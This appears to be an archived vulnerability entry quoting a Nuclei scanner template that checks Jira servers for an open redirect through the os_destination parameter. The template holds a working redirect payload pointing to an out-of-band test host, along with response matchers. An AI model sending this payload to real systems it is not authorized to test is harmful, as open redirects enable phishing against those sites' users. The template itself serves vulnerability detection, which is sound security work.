---
title: 'jira-https-mode-open-redirect: JIRA in HTTPS mode - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: atlassian
product: JIRA
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jira/jira-https-mode-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/26ThtAF3TG-_kCwhfv2k6akrVycw87gGYW5kl2wCeHWwYvf0zx8pEPSvkNHbLegs_92dm9bGwdgvE9lPoV2b2cdNsP_xqJhFne5Lzb5ee_8c
references:
- https://jira.atlassian.com/browse/JRA-38075
- https://pentest-tools.com/vulnerabilities-exploits/jira-in-https-mode-open-redirect_28420
- https://s4e.io/tools/jira-in-https-mode-open-redirect-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/48160d5d8e32a8cfd82c52ca60e287e16fb812fc
- https://blog.prophaze.com/en-gb/web-application-firewall/jira-open-redirect-vulnerability-using-os_destination
---

# jira-https-mode-open-redirect: JIRA in HTTPS mode - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/26ThtAF3TG-_kCwhfv2k6akrVycw87gGYW5kl2wCeHWwYvf0zx8pEPSvkNHbLegs_92dm9bGwdgvE9lPoV2b2cdNsP_xqJhFne5Lzb5ee_8c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：JIRA
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected Open redirect vulnerability in Jira via os_destination parameter versions 5.2.11, 6.2, and 6.2.2.

## PoC

```yaml
id: jira-https-mode-open-redirect

info:
  name: JIRA in HTTPS mode - Open Redirect
  author: 0x_Akoko
  severity: medium
  description: |
    Detected Open redirect vulnerability in Jira via os_destination parameter versions 5.2.11, 6.2, and 6.2.2.
  reference:
    - https://jira.atlassian.com/browse/JRASERVER-38075
  classification:
    cvss-metrics: CVSS:2.0/AV:N/AC:M/Au:N/C:P/I:P/A:N
    cvss-score: 5.8
    cwe-id: CWE-601
  metadata:
    verified: true
    max-request: 1
  tags: confluence,atlassian,jira,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/ThisCanBeAnything?os_destination=%2F%2Foast.pro"

    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*)(?:https?://|//|/\\\\)?[a-zA-Z0-9._@-]*oast\.pro.*$'

      - type: status
        status:
          - 302
# digest: 4a0a00473045022100af3342571929afcb7f20496474b961eb82806d6db23f3d1ba4d00bd45e741e0f02203d58152ac22af5434a2e0cecbd465839eec8ec80cc4396d9325d1fd166d0bbc5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_jira-https-mode-open-redirect-jira-in-https-mode-open-redirect.yaml`](../../pocs/2026/2026_jira-https-mode-open-redirect-jira-in-https-mode-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jira/jira-https-mode-open-redirect.yaml
- https://jira.atlassian.com/browse/JRA-38075
- https://pentest-tools.com/vulnerabilities-exploits/jira-in-https-mode-open-redirect_28420
- https://s4e.io/tools/jira-in-https-mode-open-redirect-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/48160d5d8e32a8cfd82c52ca60e287e16fb812fc
- https://blog.prophaze.com/en-gb/web-application-firewall/jira-open-redirect-vulnerability-using-os_destination
